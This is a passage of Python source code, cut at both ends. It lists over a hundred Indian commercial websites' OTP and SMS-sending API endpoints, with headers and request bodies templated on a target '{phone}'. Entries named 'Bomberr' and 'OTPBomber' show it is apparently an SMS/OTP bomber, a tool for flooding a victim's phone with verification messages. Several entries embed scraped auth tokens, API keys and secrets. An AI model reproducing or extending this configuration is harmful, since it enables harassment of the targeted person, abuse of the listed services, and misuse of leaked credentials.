                  {"Content-Type": "application/json"}, '{"phone":"{phone}","country_url_name":"in"}'),
        ApiConfig("RentoMojo", "https://www.rentomojo.com/api/RMUsers/isNumberRegistered", "POST",
                  {"Content-Type": "application/json"}, '{"phone":"{phone}"}'),
        ApiConfig("Khatabook", "https://api.khatabook.com/v1/auth/request-otp", "POST",
                  {"Content-Type": "application/json"}, '{"phone":"{phone}","app_signature":"wk+avHrHZf2"}'),
        ApiConfig("Nykaa", "https://www.nykaa.com/app-api/index.php/customer/send_otp", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded"}, "source=sms&mobile_number={phone}"),
        ApiConfig("RummyCircle", "https://www.rummycircle.com/api/fl/auth/v3/getOtp", "POST",
                  {"Content-Type": "application/json"}, '{"mobile":"{phone}","isPlaycircle":false}'),
        ApiConfig("Cosmofeed", "https://prod.api.cosmofeed.com/api/user/authenticate", "POST",
                  {"Content-Type": "application/json"}, '{"phone":"{phone}","version":"1.4.28"}'),
        ApiConfig("Revv", "https://st-core-admin.revv.co.in/stCore/api/customer/v1/init", "POST",
                  {"Content-Type": "application/json"}, '{"mobile":"{phone}","deviceType":"website"}'),
        ApiConfig("PayMe_India", "https://api.paymeindia.in/api/v2/authentication/phone_no_verify/", "POST",
                  {"Content-Type": "application/json"}, '{"phone":"{phone}","app_signature":"S10ePIIrbH3"}'),
        ApiConfig("Bomberr", "https://bomberr.onrender.com/num={phone}", "GET", {}, None),
        ApiConfig("PaisaOnSalary", "https://cms.paisaonsalary.com/api/Api/Website/InstantJourneyController/appCustomerRegisteration", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.paisaonsalary.com", "referer": "https://www.paisaonsalary.com/"},
                  '{"mobile":"{phone}","event_name":"login","utm_source":"","utm_medium":"","utm_campaign":"","utm_term":"","utm_content":""}'),
        ApiConfig("PaisaBoxx", "https://api.paisaboxx.com/identity/UserAuth/loginWithMobile?country_code=91&mobile={phone}&partner_id=6350faa323&source=hexa&campaign=delhi_5499", "POST",
                  {"Content-Type": "application/json", "Content-Length": "0", "origin": "https://www.paisaboxx.com", "referer": "https://www.paisaboxx.com/"}, "{}"),
        ApiConfig("LoanZap", "https://webapi.loanzap.in/v2/apply-loan/register-user", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.loanzap.in", "referer": "https://www.loanzap.in/"},
                  '{"name":"Binod","mobile":"{phone}","email":"test@gmail.com","terms":"1","utm_source":"","utm_campaign":""}'),
        ApiConfig("CashKredit", "https://api.cashkredit.in/v2/apply-loan/register-user", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.cashkredit.in", "referer": "https://www.cashkredit.in/"},
                  '{"pan":"ABCDE1234F","name":"Binod","mobile":"{phone}","email":"test@gmail.com","terms":"1","utm_source":"","utm_campaign":""}'),
        ApiConfig("RupeeLending", "https://rupeelending.com/apply-now/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://rupeelending.com", "referer": "https://rupeelending.com/apply-now"}, '{"mobile":"{phone}"}'),
        ApiConfig("BrightLoans", "https://brightloans.in/login-sbm", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded", "origin": "https://brightloans.in", "referer": "https://brightloans.in/apply-now"},
                  "mobile={phone}&current_page=login&is_existing_customer=2&device_id={random_md5}"),
        ApiConfig("SalaryTopUp", "https://salarytopup.in/api/Api/Website/InstantJourneyController/appCustomerRegisteration", "POST",
                  {"Content-Type": "application/json", "Auth": "MjQ4ZmY5MGM0MmM2N2EyOTJlZWE0MTBiNGU2Y2Q2NzU=", "origin": "https://salarytopup.com", "referer": "https://salarytopup.com/"},
                  '{"mobile":"{phone}","event_name":"login","utm_source":"","utm_medium":"","utm_campaign":"","utm_term":"","utm_content":""}'),
        ApiConfig("TezCredit", "https://api.tezcredit.com/identity/UserAuth/loginWithMobile?country_code=91&mobile={phone}", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.tezcredit.com", "referer": "https://www.tezcredit.com/", "Content-Length": "0"}, "{}"),
        ApiConfig("Swiggy_SMS", "https://www.swiggy.com/mapi/auth/sms-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.swiggy.com", "referer": "https://www.swiggy.com/auth"},
                  '{"mobile":"{phone}","_csrf":"wYqwp6Boyjtu-la46bXHvrfnJrrsKmi4MmM3RTGk"}'),
        ApiConfig("TataCapital_HL", "https://hlonline.tatacapital.com/APILayer/dlp/otp/services/generateOtp", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.tatacapital.com", "referer": "https://www.tatacapital.com/"},
                  '{"mobileNumber":"{phone}","isNew":1,"deviceOs":"web","sourceName":"Website","webOsCapture":"Linux aarch64","deviceCapture":"Web-Android"}'),
        ApiConfig("TataCapital_PL", "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/generateOtp", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.tatacapital.com", "referer": "https://www.tatacapital.com/"},
                  '{"mobileNumber":"{phone}","deviceOS":"Web","applSource":"PL","deviceType":"Web","deviceSubType":""}'),
        ApiConfig("TataCapital_LAP", "https://onlinelaploans.tatacapital.com/APILayer/dlp/otp/services/generateOtp", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.tatacapital.com", "referer": "https://www.tatacapital.com/"},
                  '{"mobileNumber":"{phone}","isNew":1,"deviceOs":"web","webOsCapture":"Linux aarch64","deviceCapture":"Web-Android"}'),
        ApiConfig("Univest", "https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={phone}", "GET",
                  {"origin": "https://univest.in", "referer": "https://univest.in/"}),
        ApiConfig("HeroFinCorp_Festive", "https://festive.api.herofincorp.com/v1/customer/otp/{phone}", "GET",
                  {"origin": "https://festive.herofincorp.com", "referer": "https://festive.herofincorp.com/"}),
        ApiConfig("MuscleBlaze", "https://www.muscleblaze.com/veronica/user/validate/9/{phone}/signup?plt=2&st=9", "GET",
                  {"origin": "https://www.muscleblaze.com", "referer": "https://www.muscleblaze.com/", "HKAUTH": "396144437|9l7fQT5m5HJtTrXqRZiWdQ==", "pageuri": "/", "st": "9", "plt": "2"}),
        ApiConfig("INRFlash", "https://offers.inrflash.com/campinr/index.php", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded", "origin": "https://offers.inrflash.com", "referer": "https://offers.inrflash.com/campinr/index.php"},
                  "action=send_otp&phoneNo={phone}"),
        ApiConfig("MuthootFinance", "https://www.muthootfinance.com/smsapi.php", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded", "origin": "https://www.muthootfinance.com", "referer": "https://www.muthootfinance.com/services/Insta-OD/"},
                  "mobile={phone}&pin=Xmd6TERfO1haXjo3"),
        ApiConfig("CRMSL", "https://api.crmsl.com/Api/Website/InstantJourneyController/appCustomerRegisteration", "POST",
                  {"Content-Type": "application/json", "Auth": "ZTI4MTU1MzE4NWQ2MGQyZTFhNWM0NGU3M2UzMmM3MDM=", "origin": "https://suryaloan.com", "referer": "https://suryaloan.com/"},
                  '{"mobile":"{phone}","event_name":"login","utm_source":"Value_Leaf","utm_medium":"GoogleBsub_id1}","utm_campaign":"pmax_1","utm_term":"836_01","utm_content":""}'),
        ApiConfig("Factori", "https://factori.com/login/check_user_exists", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded", "origin": "https://factori.com", "referer": "https://factori.com/my-account"},
                  "mobNumber={phone}&countryCode=91"),
        ApiConfig("Zepto", "https://bff-gateway.zepto.com/api/v1/user/customer/send-otp-sms/", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.zepto.com", "referer": "https://www.zepto.com/", "X-Requested-With": "via.bolte"},
                  '{"mobileNumber":"{phone}"}'),
        ApiConfig("OneMG", "https://www.1mg.com/auth_api/v6/create_token", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.1mg.com", "referer": "https://www.1mg.com/"},
                  '{"number":"{phone}"}'),
        ApiConfig("ShipRocket2", "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.shiprocket.in", "referer": "https://www.shiprocket.in/"},
                  '{"mobileNumber":"{phone}"}'),
        ApiConfig("GoKwik", "https://gkx.gokwik.co/v3/gkstrict/auth/otp/send", "POST",
                  {"Content-Type": "application/json", "origin": "https://gokwik.co", "referer": "https://gokwik.co/"},
                  '{"phone":"{phone}","country":"in"}'),
        ApiConfig("EntriApp", "https://entri.app/api/v3/users/check-phone/", "POST",
                  {"Content-Type": "application/json", "origin": "https://learn.entri.app", "referer": "https://learn.entri.app/"},
                  '{"phone":"+91{phone}","recaptcha_response":"dummy_token"}'),
        ApiConfig("Apna", "https://production.apna.co/api/userprofile/v1/otp/", "POST",
                  {"Content-Type": "application/json", "origin": "https://apna.co", "referer": "https://apna.co/"},
                  '{"hash_type":"original","phone_number":"91{phone}","request_id":"{timestamp}","retries":0}'),
        ApiConfig("DigiCredit", "https://customer-backend.digicredit.in/customers/customer-login", "POST",
                  {"Content-Type": "application/json", "client-id": "7de19504-f422-42dc-bd51-5ed5dfb170c1", "origin": "https://applyloan.digicredit.in", "referer": "https://applyloan.digicredit.in/"},
                  '{"phoneNo":"{phone}","journey_down":"true"}'),
        ApiConfig("Moglix", "https://apinew.moglix.com/nodeApi/v1/login/sendOtpV2", "POST",
                  {"Content-Type": "application/json", "x-platform": "PWA", "origin": "https://www.moglix.com", "referer": "https://www.moglix.com/"},
                  '{"email":"","phone":"{phone}","type":"p","source":"signup","buildVersion":"37.3.1","metaSource":"","device":"mobile"}'),
        ApiConfig("Housing2", "https://mightyzeus-mum.housing.com/api/gql?apiName=LOGIN_SEND_OTP_API", "POST",
                  {"Content-Type": "application/json", "app-name": "mobile_web_buyer", "origin": "https://housing.com", "referer": "https://housing.com/"},
                  '{"query":"mutation($phone:String){sendOtp(phone:$phone){success message}}","variables":{"phone":"{phone}"}}'),
        ApiConfig("MyMoneyBazaar", "https://mm-app-backend.mymoneybazaar.com/api/v2/authentication/phone_no_verify/", "POST",
                  {"Content-Type": "application/json", "origin": "https://web.mymoneybazaar.com", "referer": "https://web.mymoneybazaar.com/"},
                  '{"phone_number":"{phone}"}'),
        ApiConfig("Shopsy", "https://www.shopsy.in/1.rome/api/1/action/view", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.shopsy.in", "referer": "https://www.shopsy.in/login"},
                  '{"actionRequestContext":{"loginId":"{phone}","loginType":"MOBILE","verificationType":"OTP","type":"LOGIN_IDENTITY_VERIFY"}}'),
        ApiConfig("KamakshiMoney", "https://loan-api.kamakshimoney.com/customers/customer-login-byMobile?utm_source=google_kamakshi_Pmax_Disbursal_web", "POST",
                  {"Content-Type": "application/json", "origin": "https://loan.kamakshimoney.com", "referer": "https://loan.kamakshimoney.com/"},
                  '{"mobile":"{phone}"}'),
        ApiConfig("PrimeCash", "https://api.primecash.app/api/v1/user", "POST",
                  {"Content-Type": "application/json"}, '{"mobile":"{phone}","isTNCVerified":true,"hash":"O9BmoTki4+6"}'),
        ApiConfig("Allen", "https://api.allen-live.in/api/v1/auth/sendOtp?center_id=&source=home-page-login", "POST",
                  {"Content-Type": "application/json", "x-device-id": "9aad014a-4181-4fe7-99e1-9ac721e538b4", "x-client-type": "mweb", "origin": "https://allen.in", "referer": "https://allen.in/"},
                  '{"country_code":"91","phone_number":"{phone}","persona_type":"STUDENT","otp_type":"SHARED_DEFAULT"}'),
        ApiConfig("RupeeCare", "https://rc-backend.root.deployment.rupeecare.money/api/auth/get_otp", "POST",
                  {"Content-Type": "application/json", "client-id": "d8247367-fabd-48c1-8314-ea00b431c232", "origin": "https://rupeecare.money", "referer": "https://rupeecare.money/"},
                  '{"phoneNo":"{phone}","clientId":"d8247367-fabd-48c1-8314-ea00b431c232"}'),
        ApiConfig("Rupyalelo", "https://apply.rupyalelo.com/api/login", "POST",
                  {"Content-Type": "application/json", "origin": "https://apply.rupyalelo.com", "referer": "https://apply.rupyalelo.com/auth"},
                  '{"mobile":"{phone}"}'),
        ApiConfig("RoopyaMoney", "https://api.roopya.money/api/v2/customer/lead", "POST",
                  {"Content-Type": "application/json", "apiSecret": "3acd32a5276b6b968028c2e7d6471051d5df9771d9049e2fc317b8e93113bdcc",
                   "apiKey": "0025f469f0e293c539a207f2aaaa85c75f1c30191c31c44cc010c3b076ee1216",
                   "origin": "https://salarychampion.roopya.money", "referer": "https://salarychampion.roopya.money/"},
                  '{"phone":"{phone}","countryCode":"+91","ip":"152.58.58.64"}'),
        ApiConfig("Dhanrishi", "https://ub1.dhanrishi.com/api/user/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://dhanrishi.com", "referer": "https://dhanrishi.com/"},
                  '{"PAN":"ABCDE1234F","phone_number":"{phone}"}'),
        ApiConfig("SalaryOnTime", "https://journey.sotcrm.com/api/v1/journey-auth/send-otp/", "POST",
                  {"Content-Type": "application/json", "origin": "https://salaryontime.com", "referer": "https://salaryontime.com/"},
                  '{"mobile":"{phone}","utmSource":"","utmMedium":"","utmCampaign":"","utmTerm":"","sourceId":1}'),
        ApiConfig("SpeedoLoan", "https://loanapply.speedoloan.com/api/login", "POST",
                  {"Content-Type": "application/json", "origin": "https://loanapply.speedoloan.com", "referer": "https://loanapply.speedoloan.com/auth"},
                  '{"mobile":"{phone}"}'),
        ApiConfig("FastSalary", "https://apilm.fastsalary.com/api/v2/auth/send-signup", "POST",
                  {"Content-Type": "application/json", "domain": "app.fastsalary.com", "origin": "https://app.fastsalary.com", "referer": "https://app.fastsalary.com/"},
                  '{"phoneNumber":"+91{phone}","email":"test@gmail.com","occupationTypeId":"7","monthlySalary":"546481","panCard":"GDODJ5434B","brandId":"676027d3-a43c-4716-9663-7272f5df1ac7","domain":"app.fastsalary.com"}'),
        ApiConfig("CredNidhi", "https://apilm.crednidhi.com/api/v2/auth/send-signup", "POST",
                  {"Content-Type": "application/json", "domain": "app.crednidhi.com", "origin": "https://app.crednidhi.com", "referer": "https://app.crednidhi.com/"},
                  '{"phoneNumber":"+91{phone}","email":"test@gmail.com","occupationTypeId":"7","monthlySalary":"50000","panCard":"HSOSN5464B","brandId":"5d8868eb-40e8-47f8-a497-cd2ce6216c4f","domain":"app.crednidhi.com"}'),
        ApiConfig("ClickMyLoan", "https://appb.clickmyloan.com/api/v2/authentication/phone_no_verify/", "POST",
                  {"Content-Type": "application/json", "origin": "https://web.clickmyloan.com", "referer": "https://web.clickmyloan.com/"},
                  '{"phone_number":"{phone}"}'),
        ApiConfig("SuryaLoan", "https://microservices.suryaloan.com/api/v1/customer-journey/login", "POST",
                  {"Content-Type": "application/json; charset=UTF-8", "origin": "https://suryaloan.com", "referer": "https://suryaloan.com/"},
                  '{"utmSource":"Value_Leaf","utmMedium":"GoogleBsub_id1}","utmCampaign":"pmax_personal","utmTerm":"836_01","utm_content":"","mobile":"{phone}","sourceId":1}'),
        ApiConfig("CreditSea", "https://backend.creditsea.com/api/v1/otp/generate-otp", "POST",
                  {"Content-Type": "application/json", "platform": "CREDITSEA", "origin": "https://www.creditsea.com", "referer": "https://www.creditsea.com/"},
                  '{"phoneNumber":"{phone}","isWebUser":true}'),
        ApiConfig("SalarySetu", "https://backend.salarysetu.com/api/user/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://salarysetu.com", "referer": "https://salarysetu.com/"},
                  '{"PAN":"ABCDE1234F","phone_number":"{phone}"}'),
        ApiConfig("ShreeLoan", "https://loanapply.shreeloan.com/api/login", "POST",
                  {"Content-Type": "application/json", "origin": "https://loanapply.shreeloan.com", "referer": "https://loanapply.shreeloan.com/auth"},
                  '{"mobile":"{phone}"}'),
        ApiConfig("PocketCredit", "https://pocketcredit.in/api/auth/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://pocketcredit.in", "referer": "https://pocketcredit.in/auth"},
                  '{"mobile":"{phone}"}'),
        ApiConfig("ClickForMoney", "https://clickformoney.in/api/sendOtp", "POST",
                  {"Content-Type": "application/json", "origin": "https://clickformoney.in", "referer": "https://clickformoney.in/apply-now"},
                  '{"phone":"{phone}"}'),
        ApiConfig("JhatpatCash", "https://apilm.jhatpatcash.com/api/v2/auth/send-signup", "POST",
                  {"Content-Type": "application/json", "domain": "app.jhatpatcash.com", "origin": "https://app.jhatpatcash.com", "referer": "https://app.jhatpatcash.com/"},
                  '{"phoneNumber":"+91{phone}","email":"test@gmail.com","occupationTypeId":"7","monthlySalary":"537078","panCard":"GSISB5468H","brandId":"d7c6bc00-9517-4d20-86f7-78b07f18a46d","domain":"app.jhatpatcash.com"}'),
        ApiConfig("QuaLoan", "https://apilm.qualoan.com/api/v2/auth/send-signup", "POST",
                  {"Content-Type": "application/json", "domain": "app.qualoan.com", "origin": "https://app.qualoan.com", "referer": "https://app.qualoan.com/"},
                  '{"phoneNumber":"+91{phone}","email":"test@gmail.com","occupationTypeId":"7","monthlySalary":"65000","panCard":"VUJVU5675H","brandId":"4b2f828d-e7d4-45d2-be7d-f2a0ee6a70ae","domain":"app.qualoan.com"}'),
        ApiConfig("NexiLoans", "https://api-backend.nexiloans.com/user/otp/send", "POST",
                  {"Content-Type": "application/json", "origin": "https://apply.nexiloans.com", "referer": "https://apply.nexiloans.com/"},
                  '{"mobile":"{phone}"}'),
        ApiConfig("ToofanLoan", "https://apilm.toofanloan.com/api/v2/auth/send-signup", "POST",
                  {"Content-Type": "application/json", "domain": "app.toofanloan.com", "origin": "https://app.toofanloan.com", "referer": "https://app.toofanloan.com/"},
                  '{"phoneNumber":"+91{phone}","email":"test@gmail.com","occupationTypeId":"7","monthlySalary":"52800","panCard":"TSISV5434B","brandId":"4dd2f611-32b6-42a4-a14b-d493dc885000","domain":"app.toofanloan.com"}'),
        ApiConfig("Rupee4u", "https://loanapply.rupee4u.com/api/login", "POST",
                  {"Content-Type": "application/json", "origin": "https://loanapply.rupee4u.com", "referer": "https://loanapply.rupee4u.com/auth"},
                  '{"mobile":"{phone}"}'),
        ApiConfig("PaisaPop", "https://apilm.paisapop.com/api/v2/auth/send-signup", "POST",
                  {"Content-Type": "application/json", "domain": "web.paisapop.com", "origin": "https://web.paisapop.com", "referer": "https://web.paisapop.com/"},
                  '{"phoneNumber":"+91{phone}","email":"test@gmail.com","occupationTypeId":"7","monthlySalary":"538355","panCard":"FUOUR2389B","brandId":"165a2d32-d1bd-4287-b2db-104a7feee308","domain":"web.paisapop.com"}'),
        ApiConfig("Figii", "https://consumer.figii.in/api/auth/login/?mobile={phone}&partnerId=&productType=&clientToken=&programId=&sourceBy=&sourceType=", "POST",
                  {"Content-Type": "application/json", "origin": "https://consumer.figii.in", "referer": "https://consumer.figii.in/login/"},
                  '{"username":"{phone}","medium":"SMS","meta":{}}'),
        ApiConfig("MinutesLoan", "https://apilm.minutesloan.com/api/v2/auth/send-signup", "POST",
                  {"Content-Type": "application/json", "domain": "app.minutesloan.com", "origin": "https://app.minutesloan.com", "referer": "https://app.minutesloan.com/"},
                  '{"phoneNumber":"+91{phone}","email":"test@gmail.com","occupationTypeId":"7","monthlySalary":"55000","panCard":"ABCDE5438F","brandId":"0dbae4da-461a-4959-aa82-6a788de61593","domain":"app.minutesloan.com"}'),
        ApiConfig("AyushmanLoan", "https://backend.ayushmanloan.com/api/user/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://ayushmanloan.com", "referer": "https://ayushmanloan.com/"},
                  '{"PAN":"ABCDE1234F","phone_number":"{phone}"}'),
        ApiConfig("Creditt", "https://prod-v4-app-api.credittapi.com/app/auth/mobile/otp/sent", "POST",
                  {"Content-Type": "application/json", "appStore": "web_app", "api_version": "1.0",
                   "deviceId": "device_{random_id}", "trackingId": "tracking_{random_id}",
                   "appVersion": "1.0.21", "platform": "3", "origin": "https://loan.credittnow.com",
                   "referer": "https://loan.credittnow.com/"},
                  '{"mobile":"{phone}"}'),
        ApiConfig("FundsBull", "https://backend.fundsbull.com/api/user/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://fundsbull.com", "referer": "https://fundsbull.com/"},
                  '{"phone_number":"{phone}"}'),
        ApiConfig("F1SpeedLoan", "https://backend.f1speedloan.com/api/user/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://f1speedloan.com", "referer": "https://f1speedloan.com/"},
                  '{"PAN":"ABCDE1234F","phone_number":"{phone}"}'),
        ApiConfig("FundoBaba", "https://backend.fundobaba.com/api/user/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://fundobaba.com", "referer": "https://fundobaba.com/"},
                  '{"PAN":"ABCDE1234F","phone_number":"{phone}"}'),
        ApiConfig("RupeeRedee", "https://webservice-in-prod.rupeeredee.com/gate/api/v1/OTP", "POST",
                  {"Content-Type": "application/json", "platform": "Web", "origin": "https://www.rupeeredee.com", "referer": "https://www.rupeeredee.com/"},
                  '{"number":"+91{phone}","type":"Mobile"}'),
        ApiConfig("UdhaarPortal", "https://crm.udhaarportal.com/api/Api/Website/InstantJourneyController/appCustomerRegisteration", "POST",
                  {"Content-Type": "application/json; charset=UTF-8", "Auth": "ZTI4MTU1MzE4NWQ2MGQyZTFhNWM0NGU3M2UzMmM3MDM=", "origin": "https://www.udhaarportal.com", "referer": "https://www.udhaarportal.com/"},
                  '{"mobile":"{phone}","event_name":"login","utm_source":"","utm_medium":"","utm_campaign":"","utm_term":"","utm_content":""}'),
        ApiConfig("DuniyaFinance", "https://backend.duniyafinance.in/api/user/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://duniyafinance.com", "referer": "https://duniyafinance.com/"},
                  '{"PAN":"ABCDE1234F","phone_number":"{phone}"}'),
        ApiConfig("BlinkrLoan", "https://backend.blinkrloan.com/api/user/v3/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.blinkrloan.com", "referer": "https://www.blinkrloan.com/"},
                  '{"PAN":"ABCDE1234F","phone_number":"{phone}","lat":"26.123456","lng":"77.123456","url":"https://www.blinkrloan.com/apply/pan-mobile"}'),
        ApiConfig("NaukriLoans", "https://backend.naukriloans.com/api/user/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://naukriloans.com", "referer": "https://naukriloans.com/"},
                  '{"PAN":"ABCDE1234F","phone_number":"{phone}"}'),
        ApiConfig("UdharCapital", "https://www.udharcapital.com/api/send_otp.php", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded", "origin": "https://www.udharcapital.com", "referer": "https://www.udharcapital.com/apply-loan.php?slug=personal-loan"},
                  "phone={phone}"),
        ApiConfig("SalaryBolt", "https://backend.salarybolt.com/api/user/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://salarybolt.com", "referer": "https://salarybolt.com/"},
                  '{"PAN":"ABCDE1234F","phone_number":"{phone}"}'),
        ApiConfig("SabkaLoan", "https://api.sabkaloan.com/api/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://sabkaloan.com", "referer": "https://sabkaloan.com/"},
                  '{"mobile":"{phone}"}'),
        ApiConfig("PaisaInTime", "https://micro-server-for-paisaintime-nrbe5.ondigitalocean.app/api/auth/get_otp", "POST",
                  {"Content-Type": "application/json", "client-id": "08b61f94-4e99-4d4e-abe9-108a1078bbdb", "origin": "https://www.paisaintime.com", "referer": "https://www.paisaintime.com/"},
                  '{"phoneNo":"{phone}","clientId":"08b61f94-4e99-4d4e-abe9-108a1078bbdb"}'),
        ApiConfig("FastPaise", "https://backend.fastpaise.in/api/user/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://fastpaise.in", "referer": "https://fastpaise.in/"},
                  '{"PAN":"ABCDE1234F","phone_number":"{phone}"}'),
        ApiConfig("Penpencil", "https://api.penpencil.co/v1/users/register/5eb393ee95fab7468a79d189?smsType=0", "POST",
                  {"Content-Type": "application/json", "client-type": "WEB", "client-id": "5eb393ee95fab7468a79d189",
                   "origin": "https://www.pw.live", "referer": "https://www.pw.live/"},
                  '{"mobile":"{phone}","countryCode":"+91","subOrgId":"SUB-PWLI000"}'),
        ApiConfig("OTPBomber", "https://otpbomber-40jd.onrender.com/api/bomb", "POST",
                  {"Content-Type": "application/json", "origin": "https://otpbomber-40jd.onrender.com", "referer": "https://otpbomber-40jd.onrender.com/bomber"},
                  '{"phone":"{phone}","ip":"192.168.1.1","iterations":2}'),
        ApiConfig("RamFincorp", "https://loan-api.ramfincorp.com/customers/customer-login-byMobile?utm_source=Spectrum_1203M_", "POST",
                  {"Content-Type": "application/json", "origin": "https://loan.ramfincorp.com", "referer": "https://loan.ramfincorp.com/"},
                  '{"mobile":"{phone}"}'),
        ApiConfig("InCred", "https://gateway-api.incred.com/website-bff/public/v1/common/login/otpgenerate", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.incred.com", "referer": "https://www.incred.com/"},
                  '{"MOBILE":"{phone}","UTM_DETAILS":{"partnerId":"9250608873861026P"},"ON_BOARDING_TYPE":"FROM_LOAN_ENQUIRY","STATUS":"Pending"}'),
        ApiConfig("Sephora", "https://sephora.in/api/service/application/user/authentication/v1.0/login/otp?platform=6523fa5f41f4eb4c10a1d869", "POST",
                  {"Content-Type": "application/json", "authorization": "Bearer NjUyM2ZhNWY0MWY0ZWI0YzEwYTFkODY5Ong5Z0hpYWVpZA==",
                   "origin": "https://sephora.in", "referer": "https://sephora.in/"},
                  '{"mobile":"{phone}","country_code":"91"}'),
        ApiConfig("JioSaavn", "https://api1.jiosaavn.com/jio/sendOtp?__call=jio%2FsendOtp&api_version=4&_format=json&_marker=0&ctx=wap6dot0", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.jiosaavn.com", "referer": "https://www.jiosaavn.com/"},
                  '{"phone_number":"+91{phone}"}'),
        ApiConfig("Cashvia", "https://customer-backend.cashvia.in/customers/customer-login", "POST",
                  {"Content-Type": "application/json", "client-id": "7de19504-f422-42dc-bd51-5ed5dfb170c1",
                   "origin": "https://applynow.cashvia.in", "referer": "https://applynow.cashvia.in/"},
                  '{"phoneNo":"{phone}","journey_down":true}'),
        ApiConfig("RojgarKaro_SendOTP", "https://rojgarkaro.in/api/auth/sendOTP", "POST",
                  {"Content-Type": "application/json", "origin": "https://rojgarkaro.in", "referer": "https://rojgarkaro.in/"},
                  '{"mobile_no":"{phone}","isSessionActive":false}'),
        ApiConfig("RojgarKaro_Signup", "https://rojgarkaro.in/api/auth/sendOTPOnSignup", "POST",
                  {"Content-Type": "application/json", "origin": "https://rojgarkaro.in", "referer": "https://rojgarkaro.in/signup"},
                  '{"mobile_no":"{phone}","email_id":"test@gmail.com","isSessionActive":false}'),
        ApiConfig("BajajFinserv", "https://apigateway.bajajfinserv.in/apigateway/otp/sso", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.bajajfinserv.in", "referer": "https://www.bajajfinserv.in/"},
                  '{"mobileNumber":"{phone}","source":"WEB"}'),
        ApiConfig("TataCliq", "https://www.tatacliq.com/api/v1/otp/send", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.tatacliq.com", "referer": "https://www.tatacliq.com/"},
                  '{"mobile":"{phone}","state":"login"}'),
        ApiConfig("Droom", "https://api.droom.in/v1/user/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://droom.in", "referer": "https://droom.in/"},
                  '{"phone":"{phone}","country_code":"91"}'),
        ApiConfig("Yatra", "https://secure.yatra.com/social/common/yatra/action/doMobileLogin", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded", "origin": "https://www.yatra.com", "referer": "https://www.yatra.com/"},
                  "mobileNo={phone}"),
        ApiConfig("Licious", "https://www.licious.com/auth/api/v1/sendOtp", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.licious.com", "referer": "https://www.licious.com/"},
                  '{"mobile":"{phone}","countryCode":"+91"}'),
        ApiConfig("CureFoods", "https://web.curefoods.com/api/v2/auth/send-otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://web.curefoods.com", "referer": "https://web.curefoods.com/"},
                  '{"phone":"{phone}","country_code":"+91"}'),
        ApiConfig("Puma", "https://in.puma.com/on/demandware.store/Sites-IN-Site/en_IN/Login-OtpRegistration", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded", "origin": "https://in.puma.com", "referer": "https://in.puma.com/"},
                  "dwfrm_phone={phone}&format=ajax"),
        ApiConfig("Decathlon", "https://www.decathlon.in/api/v1/auth/sendOTP", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.decathlon.in", "referer": "https://www.decathlon.in/"},
                  '{"mobile":"{phone}","isLogin":true}'),
        ApiConfig("McDonalds", "https://mcdelivery.mcdonaldsindia.com/api/v1/customer/otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://mcdelivery.mcdonaldsindia.com", "referer": "https://mcdelivery.mcdonaldsindia.com/"},
                  '{"phoneNumber":"{phone}","source":"web"}'),
        ApiConfig("Dominos", "https://pizzaonline.dominos.co.in/api/v1/auth/sendOtp", "POST",
                  {"Content-Type": "application/json", "origin": "https://pizzaonline.dominos.co.in", "referer": "https://pizzaonline.dominos.co.in/"},
                  '{"phone":"{phone}","source":"WEB"}'),
        ApiConfig("Zivame", "https://www.zivame.com/auth/public/v1/otp/send", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.zivame.com", "referer": "https://www.zivame.com/"},
                  '{"phone":"{phone}","countryCode":"IN"}'),
        ApiConfig("FirstCry", "https://www.firstcry.com/api/v2/auth/sendOtp", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.firstcry.com", "referer": "https://www.firstcry.com/"},
                  '{"phone":"{phone}"}'),
        ApiConfig("Netmeds", "https://www.netmeds.com/api/v1/auth/login", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.netmeds.com", "referer": "https://www.netmeds.com/"},
                  '{"mobile":"{phone}"}'),
        ApiConfig("Tata1mg", "https://www.1mg.com/auth_api/v6/create_token", "POST",
